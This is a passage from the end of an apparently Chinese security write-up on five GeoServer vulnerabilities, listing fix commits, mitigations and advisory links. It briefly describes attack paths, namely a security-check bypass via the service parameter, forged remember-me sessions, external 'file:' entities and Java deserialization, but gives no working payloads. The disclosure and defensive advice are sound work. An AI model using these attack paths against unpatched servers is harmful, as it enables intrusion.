**GEOS-12240（漏洞一）**：超长 ID 提前返回，且异常不再挂 cause——commit：b4a4f6932e66313bec2b38b84f660e0de2cf32b9 \[20\]

**GEOS-12195（漏洞二）**：解析出服务后把规范名回写进 Request，安检与执行用同一个名字——commit（PR #9922）：e5a79f69fc6d3375fc562ca89799a01796b58e9c \[21\]

**GEOS-12199（漏洞三）**：reload 解析器改用 catalog 配置的 entity resolver， `file:` 引用不再放行——commit（PR #9928，main）：be516f34d0934caa001fae5aaae57efd170a8899 \[22\] ；3.0.x backport（PR #10080）：d258612eb5dd59a8eca0c141e9832f5753be7cdb \[23\] 。配套 GeoTools GEOT-7938（35.2）。

**remember-me 密钥（漏洞四，PR #10008）**：密钥不再读数据目录，改从 `GEOSERVER_REMEMBERME_KEY` 取，未配置则每次启动随机生成——commit：2b513c6ab7ee36ff82a3767d76c8f957740191d6 \[24\] 。注意副作用：随机密钥意味着重启后已发的 remember-me Cookie 全部失效；集群需显式设置同一 `GEOSERVER_REMEMBERME_KEY` 。

**GEOS-12239（漏洞五）**：属性值改按字符串读， `OTHER` 列不再进 `ObjectInputStream` ——commit：64d16ce80cfb9d0170301dc9ec6b5471c1564d07 \[25\]

### 2、临时缓解措施

1.反代层拒绝 `service` 参数值含 `/` 的 OGC 请求（掐断漏洞二的绕过）；

2.从 `web` 过滤链中移除 `rememberme` （掐断漏洞四的会话铸造）；

3.排查数据目录 `wfs/query/` 与 `workspaces/*/wfs/query/` 下不是自己创建的存储查询文件、 `/rest/security/usergroupservices` 里陌生的 JDBC 服务；日志里超长 `storedQuery_id` 的 400 应告警。

## 十、参考

•GHSA-4v26-c537-jvxc：https://github.com/geoserver/geoserver/security/advisories/GHSA-4v26-c537-jvxc（CVE-2026-129244） \[26\]

•GHSA-rv5g-g2r9-58rj：https://github.com/geoserver/geoserver/security/advisories/GHSA-rv5g-g2r9-58rj（CVE-2026-129243） \[27\]

•GHSA-39mw-5chv-jh47：https://github.com/geoserver/geoserver/security/advisories/GHSA-39mw-5chv-jh47（CVE-2026-120705） \[28\]

•GHSA-hgm3-wq4h-8vvq：https://github.com/geoserver/geoserver/security/advisories/GHSA-hgm3-wq4h-8vvq（CVE-2026-129245） \[29\]

•GHSA-9wf2-fcgq-vxhq：https://github.com/geoserver/geoserver/security/advisories/GHSA-9wf2-fcgq-vxhq（CVE-2026-129242） \[30\]

•修复 commits：b4a4f69 \[31\] / e5a79f6 \[32\] / be516f3 \[33\] （3.0.x: d258612 \[34\] ）/ 2b513c6 \[35\] / 64d16ce \[36\]

•版本发布：GeoServer 3.0.2 \[37\] （2026-10-17）、2.27.7 \[38\] （2026-10-18）、2.28.6 \[39\] （2026-11-02）

### References

`[1]`: *https://github.com/geoserver/geoserver/tree/3.0.0，GeoTools*  
`[2]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/platform/src/main/java/org/geoserver/platform/resource/FileSystemResourceStore.java#L416-L432*  
`[3]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L177-L193*  
`[4]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/util/OwsUtils.java*  
`[5]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/Dispatcher.java#L1258-L1267*  
`[6]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/OperationSecurityCallback.java#L47-L64*  
`[7]`: *https://github.com/geoserver/geoserver/blob/3.0.0/data/release/security/services.properties*  
`[8]`: *https://github.com/geotools/geotools/blob/35.0/modules/extension/xsd/xsd-wfs/src/main/java/org/geotools/wfs/v2_0/bindings/QueryExpressionTextTypeBinding.java#L87-L104*  
`[9]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L216-L248*  
`[10]`: *https://github.com/geotools/geotools/blob/35.0/modules/library/xml/src/main/java/org/geotools/xml/XMLUtils.java#L283-L300*  
`[11]`: *https://github.com/geotools/geotools/blob/35.0/modules/library/metadata/src/main/java/org/geotools/util/NullEntityResolver.java#L34-L61*  
`[12]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/GeoserverInitStartupListener.java#L94-L100*  
`[13]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/rememberme/RememberMeUserDetailsService.java#L47*  
`[14]`: *https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/TokenBasedRememberMeServices.java#L139*  
`[15]`: *https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/RememberMeAuthenticationFilter.java#L118*  
`[16]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JDBCUserGroupService.java#L155-L176*  
`[17]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JdbcSecurityConfigValidator.java#L96-L111*  
`[18]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/security/UsersRestController.java#L162*  
`[19]`: *https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/resources/ResourceController.java#L328-L350*  
`[20]` b4a4f6932e66313bec2b38b84f660e0de2cf32b9: *https://github.com/geoserver/geoserver/commit/b4a4f6932e66313bec2b38b84f660e0de2cf32b9*  
`[21]` e5a79f69fc6d3375fc562ca89799a01796b58e9c: *https://github.com/geoserver/geoserver/commit/e5a79f69fc6d3375fc562ca89799a01796b58e9c*  
`[22]` be516f34d0934caa001fae5aaae57efd170a8899: *https://github.com/geoserver/geoserver/commit/be516f34d0934caa001fae5aaae57efd170a8899*  
`[23]` d258612eb5dd59a8eca0c141e9832f5753be7cdb: *https://github.com/geoserver/geoserver/commit/d258612eb5dd59a8eca0c141e9832f5753be7cdb*  
`[24]` 2b513c6ab7ee36ff82a3767d76c8f957740191d6: *https://github.com/geoserver/geoserver/commit/2b513c6ab7ee36ff82a3767d76c8f957740191d6*  
`[25]` 64d16ce80cfb9d0170301dc9ec6b5471c1564d07: *https://github.com/geoserver/geoserver/commit/64d16ce80cfb9d0170301dc9ec6b5471c1564d07*  
`[26]`: *https://github.com/geoserver/geoserver/security/advisories/GHSA-4v26-c537-jvxc（CVE-2026-129244）*  
`[27]`: *https://github.com/geoserver/geoserver/security/advisories/GHSA-rv5g-g2r9-58rj（CVE-2026-129243）*  
`[28]`: *https://github.com/geoserver/geoserver/security/advisories/GHSA-39mw-5chv-jh47（CVE-2026-120705）*  
`[29]`: *https://github.com/geoserver/geoserver/security/advisories/GHSA-hgm3-wq4h-8vvq（CVE-2026-129245）*  
`[30]`: *https://github.com/geoserver/geoserver/security/advisories/GHSA-9wf2-fcgq-vxhq（CVE-2026-129242）*  
`[31]` b4a4f69: *https://github.com/geoserver/geoserver/commit/b4a4f6932e66313bec2b38b84f660e0de2cf32b9*  
`[32]` e5a79f6: *https://github.com/geoserver/geoserver/commit/e5a79f69fc6d3375fc562ca89799a01796b58e9c*  
`[33]` be516f3: *https://github.com/geoserver/geoserver/commit/be516f34d0934caa001fae5aaae57efd170a8899*  
`[34]` 3.0.x: d258612: *https://github.com/geoserver/geoserver/commit/d258612eb5dd59a8eca0c141e9832f5753be7cdb*  
`[35]` 2b513c6: *https://github.com/geoserver/geoserver/commit/2b513c6ab7ee36ff82a3767d76c8f957740191d6*  
`[36]` 64d16ce: *https://github.com/geoserver/geoserver/commit/64d16ce80cfb9d0170301dc9ec6b5471c1564d07*  
`[37]` GeoServer 3.0.2: *https://github.com/geoserver/geoserver/releases/tag/3.0.2*  
`[38]` 2.27.7: *https://github.com/geoserver/geoserver/releases/tag/2.27.7*  
`[39]` 2.28.6: *https://github.com/geoserver/geoserver/releases/tag/2.28.6*

`[40]`: *https://xz.aliyun.com/news/93520*
